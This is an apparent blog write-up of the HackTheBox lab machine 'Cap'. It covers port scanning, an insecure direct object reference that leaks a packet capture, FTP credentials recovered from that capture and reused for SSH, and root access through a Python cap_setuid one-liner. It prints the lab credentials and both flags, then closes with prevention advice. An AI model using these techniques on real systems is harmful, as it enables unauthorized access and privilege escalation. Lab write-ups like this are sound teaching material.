+++
title = "Cap (HackTheBox)"
date = "2026-12-3T10:15:45"
description = "A write up of the easy difficulty box Cap, from HackTheBox"
+++

I’ve been trying to find a good box to do and couldn’t really find one so I decided to go on HackTheBox, downside i’m stuck having to do easy and very easy boxes until I do enough boxes.

Anyway, HackTheBox ranks the box as easy, and the description says we're dealing with a web app. It’s boot to root with the objective of getting both the user and root flags.

So without further ado, let's get into the box. :3

# 0. Searching

Unlike the local boxes, we are given the IP address of the box.  
Box IP: `10.129.202.78`
My IP: `10.10.14.235`

So first things first, let’s run a port scan against the machine using `nmap -A 10.129.202.78`, which will run with (`-O`) for OS detection, (`-sV`) to grab versions, (`-sC`) to run the default scan scripts, and (`--traceroute`) to of course run a traceroute. In this case, traceroute is useless since even though it’s a box over the internet, it’s running everything on a local network. We just connect to it through OpenVPN or the box the site provides.

After running the scan, we get back.
```
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-03 08:32 -0500
Nmap scan report for 10.129.202.78
Host is up (0.096s latency).
Not shown: 997 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 fa:80:a9:b2:ca:3b:88:69:a4:28:9e:39:0d:27:d5:75 (RSA)
|   256 96:d8:f8:e3:e8:f7:71:36:c5:49:d5:9d:b6:a4:c9:0c (ECDSA)
|_  256 3f:d0:ff:91:eb:3b:f6:e1:9f:2e:8d:de:b3:de:b2:18 (ED25519)
80/tcp open  http    Gunicorn
|_http-title: Security Dashboard
|_http-server-header: gunicorn
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 25.05 seconds
```
Which means we can get through with SSH and can grab files with FTP or at least the files the FTP user has access to.

But first let's go to the web page.

# 1. Web Exploitation

![](/write-up-sources/cap/imgs/Screenshot_20261203_083521.png)

This looks like a security dashboard, and it looks like we can pull the packets coming to the server from the security snapshot tab.

![](/write-up-sources/cap/imgs/Screenshot_20261203_083833.png)

When we click the download button, it sends a GET request to the URL `/download/1`, which makes me think I can download other users' packets, so I’m going to try user ID 0.

Which it successfully downloaded the PCAP file :3
```
--2026-12-03 08:41:32--  http://10.129.202.78/download/0
Connecting to 10.129.202.78:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 9935 (9.7K) [application/vnd.tcpdump.pcap]
Saving to: ‘0’

0                                               100%[=======================================================================================================>]   9.70K  --.-KB/s    in 0s      

2026-12-03 08:41:32 (114 MB/s) - ‘0’ saved [9935/9935]
```

When reading through the PCAP file, we see some HTTP data but nothing really important since it was just the web page being loaded. BUT we do see FTP data which is plain text, and after scrolling through it we get the user and password. :3

![](/write-up-sources/cap/imgs/Screenshot_20261203_084521.png)

So we now got the user and pass pair nathan:Buck3tH4TF0RM3! :3

Now with this we can log into the FTP server.

Now we got the first flag :3
![](/write-up-sources/cap/imgs/Screenshot_20261203_084750.png)

Which is `bcb4d0dfebd9fd5fc1b8bfcc966149f8`

# 2. Shell Access
There is a high chance this dude just uses the same password for his user, so let's see.

```sh
> ssh nathan@10.129.202.78                                       (base) 
Warning: Permanently added '10.129.202.78' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
nathan@cap:~$ 
```

IT WORKED :3

Let’s try to find a SUID bit file to elevate with. For those who don’t know what SUID is, it’s a file permission for executable files that makes the executable run as the user ID of the owner. So if the executable is owned by root it runs the executable as root which we use to our advantage to exploit.

We find these files with `find /usr/bin /bin -perm -4000 -type f 2>/dev/null`, which will check the bin folders for files with the first bit of the permission being 4, which is the SUID bit.

Which we get
```sh
nathan@cap:/bin$ find /usr/bin /bin -perm -4000 -type f 2>/dev/null
/usr/bin/umount
/usr/bin/newgrp
/usr/bin/pkexec
/usr/bin/mount
/usr/bin/gpasswd
/usr/bin/passwd
/usr/bin/chfn
/usr/bin/sudo
/usr/bin/at
/usr/bin/chsh
/usr/bin/su
/usr/bin/fusermount
```

For us these binaries are useless unless you want to find a Unix vulnerability since these are the default ones. So let’s check the whole root.
```sh
nathan@cap:/bin$ find / -perm -4000 -type f 2>/dev/null
/usr/bin/umount
/usr/bin/newgrp
/usr/bin/pkexec
/usr/bin/mount
/usr/bin/gpasswd
/usr/bin/passwd
/usr/bin/chfn
/usr/bin/sudo
/usr/bin/at
/usr/bin/chsh
/usr/bin/su
/usr/bin/fusermount
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/snapd/snap-confine
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/eject/dmcrypt-get-device
/snap/snapd/11841/usr/lib/snapd/snap-confine
/snap/snapd/12398/usr/lib/snapd/snap-confine
/snap/core18/2066/bin/mount
/snap/core18/2066/bin/ping
/snap/core18/2066/bin/su
/snap/core18/2066/bin/umount
/snap/core18/2066/usr/bin/chfn
/snap/core18/2066/usr/bin/chsh
/snap/core18/2066/usr/bin/gpasswd
/snap/core18/2066/usr/bin/newgrp
/snap/core18/2066/usr/bin/passwd
/snap/core18/2066/usr/bin/sudo
/snap/core18/2066/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/snap/core18/2066/usr/lib/openssh/ssh-keysign
/snap/core18/2074/bin/mount
/snap/core18/2074/bin/ping
/snap/core18/2074/bin/su
/snap/core18/2074/bin/umount
/snap/core18/2074/usr/bin/chfn
/snap/core18/2074/usr/bin/chsh
/snap/core18/2074/usr/bin/gpasswd
/snap/core18/2074/usr/bin/newgrp
/snap/core18/2074/usr/bin/passwd
/snap/core18/2074/usr/bin/sudo
/snap/core18/2074/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/snap/core18/2074/usr/lib/openssh/ssh-keysign
```

This stumped me a bit, so I looked around the internet for some stuff, and saw something about cap which has its own SUID like thing. Instead of setting the user ID as the owner, we can just set the user ID running the program with the program. So I ran the command `getcap -r / 2>/dev/null` to find the files which we see.
```sh
nathan@cap:/$ getcap -r / 2>/dev/null
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
/usr/bin/ping = cap_net_raw+ep
/usr/bin/traceroute6.iputils = cap_net_raw+ep
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper = cap_net_bind_service,cap_net_admin+ep
```
Since there is a cap_setuid cap on the python binary, we can set the process's user id and spawn a shell as the user id :3  
In this case, set the user ID to 0 to setuid to root and spawn a shell as root :3

So let’s run the command `python3.8 -c "import os; os.setuid(0); os.system('/bin/sh')"` Which will run a Python script to set the user ID to 0, which is root, then run a shell as the user.

```sh
nathan@cap:/$ python3.8 -c "import os; os.setuid(0); os.system('/bin/sh')"
# whoami
root
```

NOW WE GOT ROOT :3

Also, looking at the /etc/passwd file, the default shell is bash, so I switched over to bash since it’s better than sh imo.

After checking the root directory, we find the last flag :3
```
root@cap:/# ls /root
root.txt  snap
root@cap:/# cat /root/root.txt
b382320c9df0aaca6a6a5eb0ad7d808f
```

With that we have finished up the machine :3
# Prevention

- Add safeguards to prevent the users from being able to access other users' data, in this case other users' packet files.
- Use SFTP since it  encrypted packets instead of plain text/unencrypted packets making it harder for usernames and passwords to be grabbed from packets since they aren’t plain text.
- NEVER have a cap_setuid on a file that lets you run arbitrary code, in this case Python.
- While it wasn’t important to note for completing the box, the user had full access to everything that the nathan Linux user had access to. In this case, it wasn’t important but is a major security risk if the user held databases or any other secretive data.
- NEVER reuse the same password, especially on the same machine for different services,  we would not have been able to access SSH if nathan hadn’t used the same password.
- Also, it would have been better if there was a key setup to log in to the machine instead of a password to increase security.

# Final Notes

This was a pretty easy but fun machine to get into, and is pretty good to teach people about privilege escalation.

Remember, even though this is just a fake scenario, this is a good reminder that stupid configuration mistakes, bad passwords, and reusing passwords can easily make your computer get compromised. This would have been a lot worse if this server was also handling real user data, which would put the real people at risk.

But with the serious bit out of the way, I recommend people do this box if you’re starting out.

Hopefully I get out of the circle of easy boxes so I get more challenges :3

Happy Hacking
![:3](/imgs/cats/cecesrhaccc1-on-tiktok-cecesrhaccc1.gif)